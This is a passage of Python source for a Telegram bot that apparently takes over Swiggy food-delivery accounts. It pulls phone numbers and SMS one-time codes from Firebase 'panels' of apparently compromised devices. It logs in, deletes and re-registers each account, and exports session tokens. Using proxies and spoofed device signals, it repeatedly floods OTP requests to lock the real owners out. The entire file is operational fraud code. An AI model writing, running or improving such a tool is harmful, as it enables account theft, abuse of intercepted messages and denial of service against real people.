        uid = _fetch_user_id_from_jwt(str(session.get("tid") or "")) or inner.get("customer_id") or inner.get("customerId")
        if uid and str(uid).strip() not in ("", "0", "None", "null"):
            session["userid"] = session["customerId"] = str(uid).strip()
            return

async def verify_otp(pending: Dict, otp: str, *, name: Optional[str] = None) -> Dict:
    phone_num = str(pending.get("phone") or "")
    dev_id = str(pending.get("deviceId") or _random_device_id())
    headers = dict(pending.get("headers") or _build_dynamic_headers(dev_id))
    for k in ("tid", "sid"):
        if pending.get(k):
            headers[k] = str(pending[k])
    headers["swuid"] = headers["deviceid"] = dev_id
    status, data = await _http_json(
        "POST",
        f"{PROFILE_BASE_URL}/api/v3/app/login/verify",
        headers=headers,
        params={"otp_source": "Sms-manual"},
        json_body={"cloningSignalsData": CLONING_SIGNALS_DATA, "otp": str(otp)},
        timeout=15,
    )
    if status != 200 or data.get("statusCode") != 0:
        return {"ok": False, "msg": data.get("statusMessage", f"Verification failed (HTTP {status})")}
    session: Dict[str, Any] = {}
    inner = data.get("data") if isinstance(data.get("data"), dict) else {}
    for k in ("token", "tid", "sid"):
        if inner.get(k) or data.get(k):
            session[k] = inner.get(k) or data.get(k)
    session["deviceId"] = str(data.get("deviceId") or inner.get("deviceId") or dev_id)
    session["mobile"] = session["phone"] = phone_num
    uid = _fetch_user_id_from_jwt(str(session.get("tid") or "")) or inner.get("customer_id") or inner.get("customerId")
    if uid and str(uid).strip() not in ("", "0", "None", "null"):
        session["userid"] = session["customerId"] = str(uid).strip()
    else:
        await complete_signup_if_needed(session, pending, phone_num, name=name)
    if not session.get("token") and session.get("tid"):
        session["token"] = session["tid"]
    return {"ok": True, "session": session}

def _auth_headers(session: Dict) -> Dict[str, str]:
    device = str(session.get("deviceId") or _random_device_id())
    h = _build_dynamic_headers(device)
    access = str(session.get("token") or "")
    tid = str(session.get("tid") or "")
    sid = str(session.get("sid") or "")
    if access:
        h["x-swiggy-auth"] = h["token"] = access
    elif tid:
        h["token"] = tid
    if tid:
        h["Tid"] = h["tid"] = tid
    if sid:
        h["sid"] = sid
    return h

def _sc(data: Dict) -> int:
    try:
        return int(data.get("statusCode")) if data.get("statusCode") is not None else -1
    except Exception:
        return -1

async def request_delete_otp(session: Dict) -> Dict:
    status, data = await _http_json("GET", f"{PROFILE_BASE_URL}/api/v1/delete/user_check", headers=_auth_headers(session), timeout=22)
    sc = _sc(data)
    return {"ok": status == 200 and sc == 28, "statusCode": sc, "msg": data.get("statusMessage") or f"HTTP {status}"}

async def confirm_delete(session: Dict, otp: str) -> Dict:
    status, data = await _http_json("POST", f"{PROFILE_BASE_URL}/api/v1/delete/user", headers=_auth_headers(session), json_body={"otp": str(otp)}, timeout=22)
    sc = _sc(data)
    return {"ok": status == 200 and sc == 33, "statusCode": sc, "msg": data.get("statusMessage") or f"HTTP {status}"}

async def signup_account(phone: str, name: str, session: Dict) -> Dict:
    h = _auth_headers(session)
    h["x-network-quality"] = "MODERATE"
    status, data = await _http_json(
        "POST",
        f"{PROFILE_BASE_URL}/api/v3/app/signup",
        headers=h,
        json_body={"cloningSignalsData": CLONING_SIGNALS_DATA, "signUp": {"mobile": phone, "name": name}},
        timeout=20,
    )
    if status != 200:
        return {"ok": False, "msg": f"HTTP {status}"}
    sc = _sc(data)
    msg = str(data.get("statusMessage", "")).lower()
    if sc == 0:
        return {"ok": True}
    if sc == 3 or "already exist" in msg:
        return {"ok": False, "msg": "ALREADY_EXIST"}
    return {"ok": False, "msg": str(data)[:120]}

def _ensure_token(session: Dict) -> Dict:
    if not session.get("token") and session.get("tid"):
        session["token"] = session["tid"]
    if not session.get("tid") and session.get("token"):
        session["tid"] = session["token"]
    return session

# ─── TELEGRAM SEND & PROGRESS ───
async def _safe_edit(query, text: str, parse_mode: str = "Markdown", reply_markup=None) -> None:
    try:
        await query.edit_message_text(text, parse_mode=parse_mode, reply_markup=reply_markup)
    except BadRequest as e:
        if "not modified" not in str(e).lower():
            log.warning(f"edit error: {e}")
    except Exception as e:
        log.warning(f"edit err: {e}")

async def _send_long_bot(bot, chat_id: int, text: str, parse_mode: str = "Markdown", reply_markup=None) -> None:
    if len(text) <= MAX_MSG:
        try:
            await bot.send_message(chat_id=chat_id, text=text, parse_mode=parse_mode, reply_markup=reply_markup)
        except Exception as e:
            log.warning(f"send: {e}")
        return
    buf, first = "", True
    for line in text.split("\n"):
        if len(buf) + len(line) + 1 > MAX_MSG:
            try:
                await bot.send_message(
                    chat_id=chat_id,
                    text=buf,
                    parse_mode=parse_mode,
                    reply_markup=reply_markup if first else None,
                )
            except Exception as e:
                log.warning(f"send: {e}")
            first = False
            buf = line
        else:
            buf = f"{buf}\n{line}" if buf else line
    if buf:
        try:
            await bot.send_message(chat_id=chat_id, text=buf, parse_mode=parse_mode, reply_markup=reply_markup if first else None)
        except Exception as e:
            log.warning(f"send: {e}")

async def _send_long_msg(message, text: str, reply_markup=None) -> None:
    if len(text) <= MAX_MSG:
        await message.reply_text(text, parse_mode="Markdown", reply_markup=reply_markup)
        return
    buf = ""
    for line in text.split("\n"):
        if len(buf) + len(line) + 1 > MAX_MSG:
            await message.reply_text(buf, parse_mode="Markdown")
            buf = line
        else:
            buf = f"{buf}\n{line}" if buf else line
    if buf:
        await message.reply_text(buf, parse_mode="Markdown", reply_markup=reply_markup)

class Progress:
    def __init__(self, bot, chat_id: int):
        self.bot = bot
        self.chat_id = chat_id
        self.message_id: Optional[int] = None
        self.last = 0.0
        self.lock = asyncio.Lock()

    async def start(self, text: str) -> None:
        try:
            m = await self.bot.send_message(chat_id=self.chat_id, text=text)
            self.message_id = m.message_id
        except Exception as e:
            log.warning(f"progress start: {e}")

    async def update(self, text: str, force: bool = False) -> None:
        if not self.message_id:
            return
        if not force and time.monotonic() - self.last < PROGRESS_EDIT_EVERY:
            return
        async with self.lock:
            if not force and time.monotonic() - self.last < PROGRESS_EDIT_EVERY:
                return
            try:
                await self.bot.edit_message_text(chat_id=self.chat_id, message_id=self.message_id, text=text)
                self.last = time.monotonic()
            except Exception:
                pass

    async def finish(self, text: str) -> None:
        if not self.message_id:
            await _send_long_bot(self.bot, self.chat_id, text)
            return
        try:
            if len(text) <= MAX_MSG:
                await self.bot.edit_message_text(chat_id=self.chat_id, message_id=self.message_id, text=text, parse_mode="Markdown")
            else:
                await _send_long_bot(self.bot, self.chat_id, text)
        except Exception:
            await _send_long_bot(self.bot, self.chat_id, text)

# ─── AUTO-LOCK & LIMIT-HIT RETRY ───
async def trigger_otp_lock_once(uid: int, phone: str, max_hits: int = 3) -> Dict[str, Any]:
    pool_tok = _proxy_pool_ctx.set(u_proxy_list(uid))
    pin_tok = _proxy_ctx.set(u_sticky_proxy(uid, phone) or "")
    sent, last_msg = 0, ""
    try:
        for i in range(max_hits):
            try:
                res = await request_otp(phone)
            except Exception as exc:
                last_msg = str(exc)[:80]
                break
            if res.get("ok"):
                sent += 1
                await asyncio.sleep(1.5)
            else:
                last_msg = str(res.get("msg") or "error")
                break
    finally:
        _proxy_ctx.reset(pin_tok)
        _proxy_pool_ctx.reset(pool_tok)
    return {"phone": phone, "sent": sent, "last_msg": last_msg}

async def run_auto_lock_cycle(bot, uid: int, chat_id: int, phones: List[str], hits_per_phone: int = 10, label: str = "3h Auto-Lock") -> None:
    if not phones:
        return
    report = [f"🔒 *{label} Report*"]
    for ph in phones:
        r = await trigger_otp_lock_once(uid, ph, max_hits=hits_per_phone)
        status = f"sent {r['sent']}x" + (f" (stopped: `{r['last_msg'][:40]}`)" if r["last_msg"] else "")
        report.append(f"• `{ph}` — {status}")
    await _send_long_bot(bot, chat_id, "\n".join(report))

async def retry_limit_hit_numbers(bot, uid: int, chat_id: int) -> None:
    if not limit_hits:
        return
    sem = asyncio.Semaphore(max(1, SEND_CONCURRENCY))
    snapshot = list(limit_hits.items())

    async def _one(phone: str, info: Dict[str, Any]) -> None:
        fb_url = info.get("fb_url", "")
        cid = info.get("client_id", "")
        if not fb_url or not cid:
            return
        async with sem:
            res = await check_and_delete_one(uid, fb_url, cid, phone, 0)
            if res.get("status") == "success":
                sr = await signup_one(uid, fb_url, cid, phone, 0, res.get("deleted", False))
                if sr.get("status") in ("success", "partial"):
                    sess = sr.get("session") or {}
                    canon = canonical_session(sess)
                    if not canon["mobile"]:
                        canon["mobile"] = phone
                    user_active_sessions.setdefault(uid, {})[canon["mobile"]] = canon
                    await _push_json(bot, uid, chat_id, canon["mobile"], session_json_text(canon))
                    clear_limit_hit(phone)
                    if canon["mobile"] not in locked_phones:
                        locked_phones.append(canon["mobile"])
                        save_locked_phones()
            else:
                reason = str(res.get("reason") or "")
                if is_limit_error(reason):
                    record_limit_hit(phone, fb_url, cid, reason)

    await asyncio.gather(*(_one(ph, inf) for ph, inf in snapshot))

async def auto_lock_loop_runner(app: Application, uid: int, chat_id: int) -> None:
    try:
        while True:
            await asyncio.sleep(LOCK_INTERVAL_SEC)
            if not automation_enabled:
                continue
            if locked_phones:
                await run_auto_lock_cycle(app.bot, uid, chat_id, list(dict.fromkeys(locked_phones)), hits_per_phone=10, label="3h Auto-Lock Cycle")
            if limit_hits:
                await retry_limit_hit_numbers(app.bot, uid, chat_id)
    except asyncio.CancelledError:
        raise

def ensure_auto_lock_loop(app: Application, uid: int, chat_id: int) -> None:
    global lock_loop_task
    if automation_enabled and (lock_loop_task is None or lock_loop_task.done()):
        lock_loop_task = asyncio.create_task(auto_lock_loop_runner(app, uid, chat_id))

def _parse_schedule_time(day_choice: str, raw_time: str) -> Optional[datetime]:
    raw_time = raw_time.strip().upper()
    now = datetime.now()
    parsed_t = None
    for fmt in ("%H:%M", "%I:%M %p", "%I:%M%p", "%I %p", "%I%p"):
        try:
            parsed_t = datetime.strptime(raw_time, fmt).time()
            break
        except ValueError:
            continue
    if parsed_t is None:
        return None
    day_dt = now.date() if day_choice == "today" else (now.date() + timedelta(days=1))
    return datetime.combine(day_dt, parsed_t)

async def scheduled_job_runner(app: Application, uid: int, chat_id: int, target_dt: datetime) -> None:
    global schedule_target_dt
    try:
        run_at = target_dt - timedelta(hours=3)
        wait_sec = (run_at - datetime.now()).total_seconds()
        if wait_sec > 0:
            await _send_long_bot(app.bot, chat_id, f"⏰ *Schedule set!*\nTarget: `{target_dt.strftime('%Y-%m-%d %H:%M')}`\nStarts: `{run_at.strftime('%Y-%m-%d %H:%M')}`")
            await asyncio.sleep(wait_sec)
        attempt = 0
        while automation_enabled:
            attempt += 1
            if user_batch_running.get(uid):
                await asyncio.sleep(5)
                continue
            before_cnt = len(u_ready_json_files(uid))
            user_batch_running[uid] = True
            user_batch_stop[uid] = False
            await run_batch(app, uid, chat_id, start_panel=1)
            if len(u_ready_json_files(uid)) > before_cnt or locked_phones:
                break
            await asyncio.sleep(30)
        schedule_target_dt = None
        ensure_auto_lock_loop(app, uid, chat_id)
    except asyncio.CancelledError:
        schedule_target_dt = None
        raise

# ─── CHECK → DELETE → SIGNUP → PANEL ───
async def check_and_delete_one(uid: int, fb_url: str, client_id: str, phone: str, panel_idx: int) -> Dict:
    pool_tok = _proxy_pool_ctx.set(u_proxy_list(uid))
    pin_tok = _proxy_ctx.set(u_sticky_proxy(uid, phone) or "")
    result = {"mobile": phone, "status": "fail", "reason": "", "deleted": False, "session": None}
    try:
        if phone in u_load_stale(uid):
            result["reason"] = "stale_blacklist"
            return result
        try:
            sdata = await request_otp(phone)
        except Exception as exc:
            sdata = {"ok": False, "msg": str(exc)[:80]}
        if not sdata.get("ok"):
            err = sdata.get("msg", "?")
            result["reason"] = f"send_fail: {err}"
            if is_limit_error(err):
                record_limit_hit(phone, fb_url, client_id, result["reason"])
            return result
        otp = await fetch_otp_from_firebase(fb_url, client_id, int(time.time() * 1000), SMS_WAIT_TIMEOUT, set())
        if not otp:
            result["reason"] = "no_otp"
            return result
        v = await verify_otp(sdata, otp)
        if not v.get("ok") or not (v.get("session") or {}).get("token"):
            err = v.get("msg", "verify_fail")
            if err in ("no_token", "stale_session"):
                result["reason"] = "stale_or_deleted"
                u_mark_stale(uid, phone)
            else:
                result["reason"] = f"verify_fail: {err}"
            return result
        session = v["session"]
        session["_fb"] = fb_url
        result["session"] = session
        d = await request_delete_otp(session)
        if not d.get("ok"):
            sc = d.get("statusCode")
            if sc == 999:
                result["reason"] = "stale_session"
                u_mark_stale(uid, phone)
            elif sc == 24:
                result["reason"] = "not_registered"
                result["status"] = "success"
            else:
                result["reason"] = f"user_check_fail: sc={sc}"
            return result
        del_otp = await fetch_otp_from_firebase(fb_url, client_id, int(time.time() * 1000), SMS_WAIT_TIMEOUT, {otp})
        if not del_otp:
            result["reason"] = "no_delete_otp"
            return result
        d2 = await confirm_delete(session, del_otp)
        if not d2.get("ok"):
            sc = d2.get("statusCode")
            if sc == 999:
                result["reason"] = "stale_session"
                u_mark_stale(uid, phone)
            else:
                result["reason"] = f"delete_fail: sc={sc}"
            return result
        result["deleted"] = True
        result["status"] = "success"
        return result
    finally:
        _proxy_ctx.reset(pin_tok)
        _proxy_pool_ctx.reset(pool_tok)

async def signup_one(uid: int, fb_url: str, client_id: str, phone: str, panel_idx: int, was_deleted: bool = False) -> Dict:
    pool_tok = _proxy_pool_ctx.set(u_proxy_list(uid))
    pin_tok = _proxy_ctx.set(u_sticky_proxy(uid, phone) or "")
    result = {"mobile": phone, "status": "fail", "reason": "", "session": None}
    try:
        if was_deleted:
            await asyncio.sleep(3.0)
        try:
            sdata = await request_otp(phone)
        except Exception as exc:
            sdata = {"ok": False, "msg": str(exc)[:80]}
        if not sdata.get("ok"):
            await asyncio.sleep(3.0)
            try:
                sdata = await request_otp(phone)
            except Exception as exc:
                sdata = {"ok": False, "msg": str(exc)[:80]}
        if not sdata.get("ok"):
            err = sdata.get("msg", "?")
            result["reason"] = f"signup_send_fail: {err}"
            if is_limit_error(err):
                record_limit_hit(phone, fb_url, client_id, result["reason"])
            return result
        otp = await fetch_otp_from_firebase(fb_url, client_id, int(time.time() * 1000), SMS_WAIT_TIMEOUT, set())
        if not otp:
            result["reason"] = "signup_no_otp"
            return result
        v = await verify_otp(sdata, otp, name=SIGNUP_NAME)
        if not v.get("ok") or not (v.get("session") or {}).get("token"):
            result["reason"] = f"signup_verify_fail: {v.get('msg')}"
            return result
        session = v["session"]
        session["_fb"] = fb_url
        s = await signup_account(phone, SIGNUP_NAME, session)
        if not s.get("ok") and s.get("msg") == "ALREADY_EXIST":
            d = await request_delete_otp(session)
            if d.get("ok"):
                del_otp = await fetch_otp_from_firebase(fb_url, client_id, int(time.time() * 1000), SMS_WAIT_TIMEOUT, {otp})
                if del_otp and (await confirm_delete(session, del_otp)).get("ok"):
                    s = await signup_account(phone, SIGNUP_NAME, session)
        if not s.get("ok"):
            result["reason"] = f"signup_api_fail: {str(s.get('msg'))[:100]}"
            if session.get("token"):
                _ensure_token(session)
                result["status"] = "partial"
                result["session"] = session
            return result
        _ensure_token(session)
        result["status"] = "success"
        result["session"] = session
        return result
    finally:
        _proxy_ctx.reset(pin_tok)
        _proxy_pool_ctx.reset(pool_tok)

async def _push_json(bot, uid: int, chat_id: int, phone: str, txt: str) -> str:
    path = u_store_session_txt(uid, phone, txt)
    bio = io.BytesIO((phone + "\n" + txt.strip() + "\n").encode("utf-8"))
    bio.name = f"{phone}.txt"
    try:
        await bot.send_document(chat_id=chat_id, document=bio, filename=f"{phone}.txt", caption=f"✅ {phone}")
    except Exception as e:
        log.warning(f"send json {phone}: {e}")
    return path

async def process_panel(uid: int, fb_url: str, panel_idx: int, total_panels: int, bot, chat_id: int) -> Dict[str, Any]:
    counts: Dict[str, Any] = {"checked": 0, "deleted": 0, "signed_up": 0, "failed": 0, "stale": 0, "empty_db": False}
    short_fb = _short(fb_url)
    clients = await fetch_clients(fb_url)
    if not clients:
        counts["empty_db"] = True
        await _send_long_bot(bot, chat_id, f"📊 Panel {panel_idx}/{total_panels} (`{short_fb}`)\n   Status: 0 online devices found (marked for removal)")
        return counts
    devs: List[Dict] = []
    for c in clients:
        phone = c.get("phone")
        if not phone or phone in ("-", "—"):
            phone = await fetch_phone_from_messages(fb_url, c["id"])
        clean = _clean_phone(phone) if phone else None
        if clean:
            devs.append({"client_id": c["id"], "phone": clean, "fb_url": fb_url})
    if not devs:
        counts["empty_db"] = True
        await _send_long_bot(bot, chat_id, f"📊 Panel {panel_idx}/{total_panels} (`{short_fb}`)\n   Status: {len(clients)} online device(s), 0 valid phone numbers (marked for removal)")
        return counts

    sem = asyncio.Semaphore(max(1, SEND_CONCURRENCY))

    async def _check(dev):
        async with sem:
            try:
                return await check_and_delete_one(uid, dev["fb_url"], dev["client_id"], dev["phone"], panel_idx)
            except Exception as exc:
                return {"mobile": dev["phone"], "status": "fail", "reason": f"exc:{str(exc)[:60]}", "deleted": False, "session": None}

    check_results = await asyncio.gather(*(_check(d) for d in devs))
    survivors = []
    check_lines = [f"📊 Panel {panel_idx}/{total_panels} (`{short_fb}`) Check Results"]
    for r in check_results:
        counts["checked"] += 1
        ph = r.get("mobile", "?")
        rsn = r.get("reason") or ("deleted" if r.get("deleted") else "ok")
        if rsn == "stale_blacklist":
            counts["stale"] += 1
        if r.get("status") == "success":
            if r.get("deleted"):
                counts["deleted"] += 1
            survivors.append(r)
            check_lines.append(f"• `{ph}` — ✅ {rsn}")
        else:
            counts["failed"] += 1
            check_lines.append(f"• `{ph}` — ❌ {rsn}")
    check_lines.append(f"\nChecked: *{counts['checked']}* | Deleted: *{counts['deleted']}* | Fail: *{counts['failed']}* | Stale: *{counts['stale']}*")
    await _send_long_bot(bot, chat_id, "\n".join(check_lines))
    if not survivors:
        return counts

    async def _signup(r):
        async with sem:
            try:
                cid = next((d["client_id"] for d in devs if d["phone"] == r["mobile"]), None)
                return await signup_one(uid, fb_url, cid, r["mobile"], panel_idx, r.get("deleted", False))
            except Exception as exc:
                return {"mobile": r["mobile"], "status": "fail", "reason": f"exc:{str(exc)[:60]}", "session": None}

    signup_results = await asyncio.gather(*(_signup(r) for r in survivors))
    usess = user_active_sessions.setdefault(uid, {})
    newly_created: List[str] = []
    signup_lines = [f"🧾 Panel {panel_idx}/{total_panels} (`{short_fb}`) Signup Results"]
    for sr in signup_results:
        ph = sr.get("mobile", "?")
        if sr.get("status") in ("success", "partial"):
            counts["signed_up"] += 1
            sess = sr.get("session") or {}
            signup_lines.append(f"• `{ph}` — ✅ {sr.get('status')}")
            canon = canonical_session(sess)
            if not canon["mobile"]:
                canon["mobile"] = ph
            usess[canon["mobile"]] = canon
            await _push_json(bot, uid, chat_id, canon["mobile"], session_json_text(canon))
            if canon["mobile"]:
                clear_limit_hit(canon["mobile"])
                newly_created.append(canon["mobile"])
                if canon["mobile"] not in locked_phones:
                    locked_phones.append(canon["mobile"])
                    save_locked_phones()
        else:
            counts["failed"] += 1
            signup_lines.append(f"• `{ph}` — ❌ {sr.get('reason') or 'signup_fail'}")
    await _send_long_bot(bot, chat_id, "\n".join(signup_lines))
    if newly_created and automation_enabled:
        await run_auto_lock_cycle(bot, uid, chat_id, list(dict.fromkeys(newly_created)), hits_per_phone=3, label="Post-JSON 3x OTP Lock")
    return counts

async def run_batch(app: Application, uid: int, chat_id: int, start_panel: int = 1) -> None:
    if not chat_id:
        user_batch_running[uid] = False
        return
    user_batch_stop[uid] = False
    snap = {"checked": 0, "deleted": 0, "signed_up": 0, "failed": 0, "stale": 0}
    user_batch_snapshots[uid] = snap
    dead_fb_urls: List[str] = []
    progress: Optional[Progress] = None
    try:
        fb_urls = load_firebase_urls(uid)
        if not fb_urls:
            await _send_long_bot(app.bot, chat_id, "❌ No Firebase URLs configured. Tap ➕ Add Firebase.", reply_markup=main_keyboard(uid))
            return
        total_panels = len(fb_urls)
        start_idx = max(1, min(int(start_panel), total_panels))
        progress = Progress(app.bot, chat_id)
        await progress.start(f"🔥 FIREBASE LIVE\n━━━━━━━━━━━━━━━━\n🔄 Starting from panel {start_idx}/{total_panels}…")
        for i, fb_url in enumerate(fb_urls, 1):
            if i < start_idx:
                continue
            if user_batch_stop.get(uid):
                break
            await progress.update(
                f"🔥 FIREBASE LIVE\n━━━━━━━━━━━━━━━━\n"
                f"📱 Panel {i}/{total_panels} (`{_short(fb_url)}`)\n"
                f"   Checked  : {snap['checked']}\n"
                f"   Deleted  : {snap['deleted']}\n"
                f"   Signed up: {snap['signed_up']}\n"
                f"   Failed   : {snap['failed']}\n"
                f"   Stale    : {snap['stale']}",
                force=True,
            )
            try:
                c = await process_panel(uid, fb_url, i, total_panels, app.bot, chat_id)
            except Exception as exc:
                log.exception(f"[U{uid}] panel {i} crashed: {exc}")
                c = {}
            if c.get("empty_db"):
                dead_fb_urls.append(fb_url)
            for k in snap:
                snap[k] += int(c.get(k, 0) or 0)
        removed_count = remove_firebase_urls_bulk(uid, dead_fb_urls) if dead_fb_urls else 0
        report = (
            ("🛑 *Batch Stopped*" if user_batch_stop.get(uid) else "🏁 *Batch Complete*")
            + f"\n\nStart Panel: {start_idx}/{total_panels}\n"
            f"Checked    : {snap['checked']}\n"
            f"Deleted    : {snap['deleted']}\n"
            f"Signed up  : {snap['signed_up']}\n"
            f"Failed     : {snap['failed']}\n"
            f"Stale      : {snap['stale']}\n"
            f"Removed 0# : {removed_count}\n"
            f"Limit Hits : {len(limit_hits)}"
        )
        await progress.finish(report)
        if dead_fb_urls:
            bio = io.BytesIO(("\n".join(dead_fb_urls) + "\n").encode("utf-8"))
            fname = f"removed_dead_firebases_{int(time.time())}.txt"
            bio.name = fname
            await app.bot.send_document(
                chat_id=chat_id,
                document=bio,
                filename=fname,
                caption=f"🗑 Auto-removed {len(dead_fb_urls)} Firebase panel(s) with 0 valid numbers.",
                reply_markup=main_keyboard(uid),
            )
        if locked_phones or limit_hits:
            ensure_auto_lock_loop(app, uid, chat_id)
    except asyncio.CancelledError:
        if progress:
            await progress.finish("🛑 Batch cancelled.")
        raise
    finally:
        user_batch_running[uid] = False
        user_batch_stop[uid] = False
        user_batch_snapshots.pop(uid, None)

# ─── UI & HANDLERS ───
def main_keyboard(uid: int = 0) -> ReplyKeyboardMarkup:
    rows = [
        [KeyboardButton("🚀 Run Batch"), KeyboardButton("⏰ Schedule")],
        [KeyboardButton("📊 Status"), KeyboardButton("✍️ Manual")],
        [KeyboardButton("📄 Convert to TXT"), KeyboardButton("➕ Add Firebase")],
        [KeyboardButton("📋 List Firebase"), KeyboardButton("➖ Remove Firebase")],
        [KeyboardButton("🌐 Proxies"), KeyboardButton("📤 Withdraw")],
        [KeyboardButton("🚪 Reset")],
    ]
    if uid and is_admin(uid):
        rows.append([KeyboardButton("➕ Add Admin"), KeyboardButton("🛠 Admin Panel")])
    return ReplyKeyboardMarkup(rows, resize_keyboard=True)

def running_keyboard() -> ReplyKeyboardMarkup:
    return ReplyKeyboardMarkup([[KeyboardButton("🛑 Stop Batch")], [KeyboardButton("📊 Status")]], resize_keyboard=True)

def schedule_keyboard() -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup([
        [InlineKeyboardButton("📅 Today", callback_data="sch:today"), InlineKeyboardButton("📅 Tomorrow", callback_data="sch:tomorrow")],
        [InlineKeyboardButton("🟢 Automation: ON" if automation_enabled else "🔴 Automation: OFF", callback_data="sch:toggle")],
        [InlineKeyboardButton(f"⏳ Limit Hits ({len(limit_hits)})", callback_data="sch:limits")],
    ])

def admin_keyboard() -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup([
        [InlineKeyboardButton("📢 Broadcast", callback_data="adm:broadcast"), InlineKeyboardButton("👥 Authorized Users", callback_data="adm:users")],
        [InlineKeyboardButton(f"⏳ Limit Hits ({len(limit_hits)})", callback_data="sch:limits")],
        [InlineKeyboardButton("🔥 Clear My Firebase URLs", callback_data="adm:clear_fb")],
        [InlineKeyboardButton("◀️ Close", callback_data="adm:close")],
    ])

def _clear_modes(context: ContextTypes.DEFAULT_TYPE, keep: Optional[str] = None) -> None:
    for k in (
        "awaiting_txt_convert",
        "awaiting_fb_add",
        "awaiting_batch_start",
        "awaiting_add_admin",
        "awaiting_broadcast",
        "awaiting_schedule_time",
        "awaiting_proxy_add",
        "await_withdraw",
        "manual",
    ):
        if k != keep:
            context.user_data.pop(k, None)

async def start_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if update.effective_chat.type != "private":
        return
    user = update.effective_user
    if not is_approved(user.id):
        await update.message.reply_text("🚫 *Access Denied.*", parse_mode="Markdown")
        return
    context.user_data.clear()
    if is_admin(user.id):
        save_admin_chat(update.effective_chat.id)
    register_user(user)
    urls = load_firebase_urls(user.id)
    plist = u_proxy_list(user.id)
    fb_line = "\n".join(f"• `{_short(u)}`" for u in urls[:15]) if urls else "• _none_"
    await update.message.reply_text(
        f"🌙 *Swiggy Auto Bot v5.2 (Merged)*\n\n"
        f"*Firebases:* {len(urls)}\n{fb_line}\n"
        f"*Proxies:* {len(plist)} · *Limit Hits:* `{len(limit_hits)}`\n"
        f"*Signup Name:* `{SIGNUP_NAME}`",
        parse_mode="Markdown",
        reply_markup=main_keyboard(user.id),
    )

async def button_handler(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if update.effective_chat.type != "private":
        return
    chat_id = update.effective_chat.id
    uid = update.effective_user.id if update.effective_user else chat_id
    if not is_approved(uid):
        await update.message.reply_text("🚫 *Access Denied.*", parse_mode="Markdown")
        return
    text = (update.message.text or "").strip()
    _clear_modes(context)

    if text == "⏰ Schedule":
        sch = f"`{schedule_target_dt.strftime('%Y-%m-%d %H:%M')}`" if schedule_target_dt else "_none_"
        await update.message.reply_text(
            f"⏰ *Schedule & Automation*\nTarget: {sch}\nAuto: *{'ON' if automation_enabled else 'OFF'}*\nLocked: *{len(locked_phones)}* · Limit Hits: *{len(limit_hits)}*",
            parse_mode="Markdown",
            reply_markup=schedule_keyboard(),
        )
        return
    if text == "📄 Convert to TXT":
        context.user_data["awaiting_txt_convert"] = True
        await update.message.reply_text("📄 Send any file to convert to `.txt` (`/cancel` to exit).", parse_mode="Markdown")
        return
    if text == "➕ Add Admin":
        if not is_admin(uid):
            await update.message.reply_text("🚫 *Access Denied.*", parse_mode="Markdown")
            return
        context.user_data["awaiting_add_admin"] = True
        await update.message.reply_text("👤 Send numeric Telegram User ID to grant bot access (`/cancel` to abort).", parse_mode="Markdown")
        return
    if text == "🛠 Admin Panel":
        if not is_admin(uid):
            await update.message.reply_text("🚫 *Access Denied.*", parse_mode="Markdown")
            return
        extra_users = [u for u in bot_users if u not in ADMIN_IDS and is_approved(u)]
        await update.message.reply_text(
            f"🛠 *Admin Panel*\nAdmins: `{', '.join(str(a) for a in sorted(ADMIN_IDS))}`\nAuthorized Users: *{len(extra_users)}*\nAutomation: *{'ON' if automation_enabled else 'OFF'}*",
            parse_mode="Markdown",
            reply_markup=admin_keyboard(),
        )
        return
    if text == "➕ Add Firebase":
        context.user_data["awaiting_fb_add"] = True
        await update.message.reply_text("➕ Send Firebase URL(s) directly or upload a file (`.txt`, `.json`, `.csv`).", parse_mode="Markdown")
        return
    if text == "📋 List Firebase":
        urls = load_firebase_urls(uid)
        if not urls:
            await update.message.reply_text("📋 No Firebase URLs configured.")
            return
        await _send_long_msg(update.message, "\n".join([f"📋 *{len(urls)} Firebase(s):*", ""] + [f"{i}. `{u}`" for i, u in enumerate(urls, 1)]))
        return
    if text == "➖ Remove Firebase":
        urls = load_firebase_urls(uid)
        if not urls:
            await update.message.reply_text("❌ No Firebase URLs to remove.")
            return
        rows = [[InlineKeyboardButton(f"❌ {_short(u)}", callback_data=f"fb_del:{i}")] for i, u in enumerate(urls[:30])]
        rows.append([InlineKeyboardButton(f"🗑 Remove ALL ({len(urls)})", callback_data="fb_del_all")])
        await update.message.reply_text("Select to remove:", reply_markup=InlineKeyboardMarkup(rows))
        return
    if text == "🌐 Proxies":
        plist = u_proxy_list(uid)
        lines = [f"🌐 *Proxies:* {len(plist)}"] + ([f"{i}. `{mask_proxy(p)}`" for i, p in enumerate(plist[:20], 1)] if plist else ["_None_"])
        kb = InlineKeyboardMarkup([
            [InlineKeyboardButton("➕ Add", callback_data="px:add"), InlineKeyboardButton("🗑 Remove", callback_data="px:rm")],
            [InlineKeyboardButton("🧹 Clear ALL", callback_data="px:clear")],
        ])
        await update.message.reply_text("\n".join(lines), parse_mode="Markdown", reply_markup=kb)
        return
    if text == "🛑 Stop Batch":
        btask = user_batch_tasks.get(uid)
        if not user_batch_running.get(uid) and (btask is None or btask.done()):
            await update.message.reply_text("ℹ️ No batch running.", reply_markup=main_keyboard(uid))
            return
        user_batch_stop[uid] = True
        if btask and not btask.done():
            btask.cancel()
        await update.message.reply_text("🛑 Batch stopped.", reply_markup=main_keyboard(uid))
        return
    if text == "🚀 Run Batch":
        if user_batch_running.get(uid):
            await update.message.reply_text("⏳ Batch already running.", reply_markup=running_keyboard())
            return
        urls = load_firebase_urls(uid)
        if not urls:
            await update.message.reply_text("❌ Add a Firebase URL first.")
            return
        context.user_data["awaiting_batch_start"] = True
        await update.message.reply_text(f"🔢 Enter start panel (1 to {len(urls)}) or `/cancel`.", parse_mode="Markdown")
        return
    if text == "✍️ Manual":
        context.user_data["manual"] = {"step": "phone"}
        await update.message.reply_text("📱 Enter 10-digit mobile number:", parse_mode="Markdown")
        return
    if text == "📊 Status":
        urls = load_firebase_urls(uid)
        usess = user_active_sessions.get(uid) or {}
        lines = [
            "📊 *Status*",
            f"Running    : *{'Yes' if user_batch_running.get(uid) else 'No'}*",
            f"Automation : *{'ON' if automation_enabled else 'OFF'}*",
            f"Auto-Lock  : *{len(locked_phones)}*",
            f"Limit Hits : *{len(limit_hits)}*",
            f"FBs        : *{len(urls)}*",
            f"Sessions   : *{len(usess)}*",
            f"Proxies    : *{len(u_proxy_list(uid))}*",
            f"Stale      : *{len(u_load_stale(uid))}*",
        ]
